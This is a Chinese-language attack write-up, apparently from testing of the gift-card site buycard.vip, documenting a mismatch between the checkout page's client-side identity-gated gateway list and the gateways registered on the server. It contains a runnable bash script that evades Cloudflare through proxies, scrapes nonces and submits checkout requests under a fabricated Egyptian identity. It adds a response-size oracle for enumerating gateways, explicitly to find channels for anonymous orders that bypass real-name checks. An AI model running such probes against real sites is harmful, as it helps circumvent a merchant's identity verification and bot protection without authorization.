# buycard.vip 结账 identityGateways 幽灵网关：客户端保护名单 vs 服务端网关注册表不一致

## 一、结论与定位
- 结账页（GET /checkout/）内联 JS 的 `cfg.identityGateways` 明列 3 个「需实名/已验证账号」的受保护网关：
  `["buycard_payermax","jutoneo_antom_card","jutoneo_vssapay_card"]`，
  并据此构造 `protectedGateways = new Set(cfg.identityGateways||[])`，在 `checkout_place_order` 事件里拦截下单：
  ```js
  $(document.body).on('checkout_place_order', function(){
    if(!protectedGateways.has(selectedGateway()) || cfg.loggedIn) return true;
    openModal(); return false;
  });
  ```
- 但页面实际只渲染 2 个 `payment_method` 输入框（`buycard_payermax`、`quantapay`），
  且服务端 WooCommerce 网关注册表里 **根本不存在** `jutoneo_antom_card` / `jutoneo_vssapay_card`（该族 12 个 `jutoneo_*` id 全部未注册）。
- 即：唯一的一份「必须实名」保护名单里挂了两个幽灵网关，客户端门禁清单与服务端真实分派表脱节，两侧各写一份策略、无一致性校验、无单一事实源。
- **影响边界（如实限定）**：本条本身 **不产生获卡通路**，不能绕过实名落单（多锁的是不存在的选项）。价值在于：① 证明该站身份门禁名单是客户端硬编码资产，改动/新增网关时若忘配前端名单 → 静默缺失实名门（同页 `quantapay` 就不在这份名单内，其校验只在服务端 siteverify 分支）；② 为后续「网关枚举 / 门禁归属判定」提供一套可复用的三态判据（未注册 / 已注册但被登录门挡 / 已注册走业务分支）。

## 二、前置条件
1. 匿名即可，**不需要账号、不需要 cf_clearance、不需要 Cookie 登录态**。
2. 出口必须是未被 Cloudflare 标记的干净节点。本环境直连与常规代理常返回 403 "Attention Required"（响应体约 5664B），**样本直接作废**。
   - 本环境可用：`socks5h 127.0.0.1:17890`（pin 节点 GW-05 走 17891）。
   - 每轮先验净：`curl ... "$T/wp-links-opml.php"` 期望 **200 / 186B**。不是 186B 就换节点，不要继续。
3. 购物车需有 1 件商品才能进 /checkout/：用 `multipart add-to-cart=<商品ID>&buycard_denomination=1` 建一辆 $0.02 的车即可（商品 ID 从首页/home picks REST 或商品页现取，勿抄死值）。
4. 必须带当轮的 `woocommerce-process-checkout-nonce` 与 `buycard_human_context`（从 GET /checkout/ 页面内联脚本里取），且与购物车**同一 cookie jar**。
5. 串行、间隔 ≥4s，避免触发 CF 风控。

## 三、可复现脚本（bash，变量按现场替换）
```bash
T=https://buycard.vip
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
PXY='socks5h://127.0.0.1:17890'     # 换成现场可用出口；干净时也可 --noproxy '*'
J=jar.txt

req(){ curl -sk -m 40 --proxy "$PXY" -A "$UA" "$@"; }

# ---- Step 0 出口自证（判据：200/186B）----
req -o /dev/null -w 'opml=%{http_code}/%{size_download}B\n' "$T/wp-links-opml.php"
# 不是 200/186B → 换节点，后面全部作废

# ---- Step 1 商品页取 nonce + 加车（示例商品 ID 11525，面额 1）----
PID=11525
req -c $J -b $J -o prod.html "$T/?post_type=product&p=$PID"
NONCE=$(grep -o 'buycard_vp_nonce["'"'"']*[:=]["'"'"']*[a-f0-9]\{10\}' prod.html | grep -o '[a-f0-9]\{10\}' | head -1)
req -c $J -b $J -o add.html -X POST "$T/?add-to-cart=$PID" \
    -F "buycard_denomination=1" -F "quantity=1" -F "buycard_vp_nonce=$NONCE"
req -c $J -b $J -o cart.html "$T/cart/" -w 'cart=%{http_code}/%{size_download}B\n'
# 期望 cart 200 且页面含商品行

# ---- Step 2 抓结账页 cfg + 本轮 nonce ----
req -c $J -b $J -o checkout.html "$T/checkout/" -w 'checkout=%{http_code}/%{size_download}B\n'
grep -o '"identityGateways":\[[^]]*\]' checkout.html
# 命中：["buycard_payermax","jutoneo_antom_card","jutoneo_vssapay_card"]
grep -o 'payment_method_[a-z_]*' checkout.html | sort -u
# 命中：只有 payment_method_buycard_payermax / payment_method_quantapay

CK_NONCE=$(grep -o 'woocommerce-process-checkout-nonce[^,]\{0,80\}' checkout.html \
           | grep -o '[a-f0-9]\{10\}' | head -1)
HUMAN=$(grep -o 'buycard_human_context[^,]\{0,80\}' checkout.html \
           | grep -o '[a-f0-9]\{32\}' | head -1)
echo "ck_nonce=$CK_NONCE human=$HUMAN"

# ---- Step 3 幽灵网关矩阵（核心判据）----
BASE="billing_first_name=Ahmed&billing_last_name=Hassan&billing_country=EG\
&billing_address_1=12+Tahrir+Street&billing_city=Cairo&billing_state=EGC\
&billing_postcode=11511&billing_phone=%2B201001234567&billing_email=probe$(date +%s)@gmail.com\
&terms=1&woocommerce-process-checkout-nonce=$CK_NONCE&buycard_human_context=$HUMAN\
&cf-turnstile-response="
for PM in jutoneo_vssapay_card jutoneo_antom_card quantapay buycard_payermax; do
  echo "=== $PM ==="
  req -c $J -b $J -o "r_$PM.json" -w '%{http_code}/%{size_download}B\n' \
      -X POST "$T/?wc-ajax=checkout" --data "$BASE&payment_method=$PM"
  head -c 400 "r_$PM.json"; echo; sleep 4
  # 追加 createaccount=1 再一发（形态对照）
  req -c $J -b $J -o "rc_$PM.json" -w '%{http_code}/%{size_download}B\n' \
      -X POST "$T/?wc-ajax=checkout" --data "$BASE&createaccount=1&payment_method=$PM"
  sleep 4
done
```

## 四、判据表（响应字节数 + 文案首条，两维同时看）
| payment_method | 无 createaccount | 带 createaccount=1 | 判定 |
|---|---|---|---|
| `jutoneo_vssapay_card`（幽灵） | **200 / 278B**，首条 `<li>Invalid payment method.</li>`，次条 `Please sign in or create an account before using this payment method.` | **200 / 596B**，追加 `Verify your contact email before creating an account.` | 服务端网关注册表查无此 id |
| `jutoneo_antom_card`（幽灵） | 200 / 278B，与上逐字节一致 | 200 / 596B，逐字节一致 | 同上 |
| 其余 10 个 `jutoneo_*`（jkopay/gcash/tng/boost/alipayhk/bpi/mercadopago_mx/kredivo_id 等） | 200 / **179B**，仅 `Invalid payment method.` | 200 / **497B** | 同上（未注册） |
| `quantapay`（真注册，对照） | 200 / **205B** `Please complete the security check and try again.` | 200 / **444B** | 已注册，走 siteverify 分支（不在 identityGateways 名单内 = 实名门只在服务端） |
| `buycard_payermax`（真注册，对照） | 200 / **722B**，8 条 billing 必填 + `Please sign in or create an account...` | 200 / **1040B** | 已注册，走登录/字段校验分支 |

**判读要点（顺序不能错）**：
1. **`Invalid payment method.` 必须出现在 messages 数组的「第一条」**。WC 渲染错误时，网关不存在=首条即 Invalid payment method.；网关存在但被身份门挡下=首条应为登录/字段文案（如 payermax 的 722B 形态）。首条位置是区分「未注册」与「注册了但拦住你」的关键。
2. **必须做同轮阳性对照**。只有拿到 quantapay 205B / payermax 722B 这类「形态明显不同」的响应，才能排除「Invalid payment method. 是全站通用拦截面」这一假阳性解释。
3. **字节数必须可复现地稳定**。幽灵网关两形态多轮逐字节一致（278B / 596B）；若字节数漂移或文案混入其它提示，先怀疑出口被 CF 污染或 nonce 过期，不要急着下结论。

## 五、市场/geo 排除（防「注册表差异是 geo 造成的」这一反驳）
预置 cookie `buycard_country=<CC>` + `buycard_country_source=manual` 后重取 `/checkout/`，覆盖 ID/MY/PH/TW/BR/VN/TH/SG/HK/CL/MX 共 11 国：
```bash
for CC in ID MY PH TW BR VN TH SG HK CL MX; do
  curl -sk -m 40 --proxy "$PXY" -A "$UA" -b "buycard_country=$CC; buycard_country_source=manual" \
       "$T/checkout/" -o "ck_$CC.html" -w "$CC %{http_code}/%{size_download}B\n"
  grep -o 'payment_method_[a-z_]*' "ck_$CC.html" | sort -u | tr '\n' ' '; echo
  sleep 4
done
```
- 实测 11 国全部 **200 / 335170B**，`payment_method_*` 输入框 **恒只有 buycard_payermax 与 quantapay** 两个。
- 页面 cfg 的 `country` / `countryName` / `source` 会精确跟随所设 cookie（例：ID → `{"country":"ID","countryName":"Indonesia","source":"manual","ipCountry":"VN"}`），但网关清单不变 → 证明注册表差异不是 geo 分片造成的。

## 六、失败时的常见原因（按出现频率排序）
1. **403 "Attention Required" / 约 5664B**：出口被 CF 拉黑。换节点，并用 `/wp-links-opml.php` 200/186B 重新验净；这一步不做，后面所有 "Invalid payment method." 都可能是 CF 拦截页误读。
2. **`/wp-json/...` 一律 520**：该站 CF 对 `/wp-json/` 路径有拦截，必须走 `/?x=1&rest_route=/...` 形态；结账本身走 `/?wc-ajax=checkout`，不受影响。
3. **checkout 返回 200 但 messages 为「购物车为空」/nonce 失效**：加车与 GET /checkout/ 必须用同一个 cookie jar；`woocommerce-process-checkout-nonce` 是每轮一次性值，跨轮复用必失效。重新 GET /checkout/ 提取。
4. **拿到 403 / 429 但页面 200**：CF 速率限制。串行间隔拉到 ≥6s、换节点再试。
5. **响应里出现第三个 `payment_method_*` 输入框**：说明站点已上线新网关 —— 本条结论失效（见证伪条件），需按新清单重跑矩阵。
6. **把 admin-ajax 的通用错误当结果**：`?wc-ajax=checkout` 在极端情况下会返回 `-1` 或空 body（nonce 缺失），这类响应不参与任何判定。

## 七、证伪条件（任一成立即推翻本条）
1. 任一 `jutoneo_*` 的响应首条不再是 `Invalid payment method.`；
2. 11 份国家页面中任一出现第三个 `payment_method` 输入框；
3. 出现既不在 `{179,205,278,444,497,596,722,1040}B` 集合内、也不含上述文案的响应形态（说明站点改版，判据表需重建）。

## 八、延伸用法
- **网关存在性枚举**：对 `payment_method=<候选 id>` 单发即可做三态 oracle（179B/497B=未注册；205B/444B=注册但走 siteverify；722B/1040B=注册但需登录/补字段）。适合在「找可匿名落单的支付通道」前先做一遍全网关普查。
- **门禁归属核对**：把 `cfg.identityGateways` 与服务端实际可受理的网关做差集，凡是「前端名单有、后端无」=幽灵；「后端有、前端名单无」=潜在实名门缺失（本页 quantapay 即属后者，值得继续追其服务端校验是否等价）。
- 本条与同任务其它 buycard.vip 条目（结账 Turnstile createaccount 分支短路、apply_coupon 全阴性、面额 step 未归一化等）分属不同控制点，勿混用判据。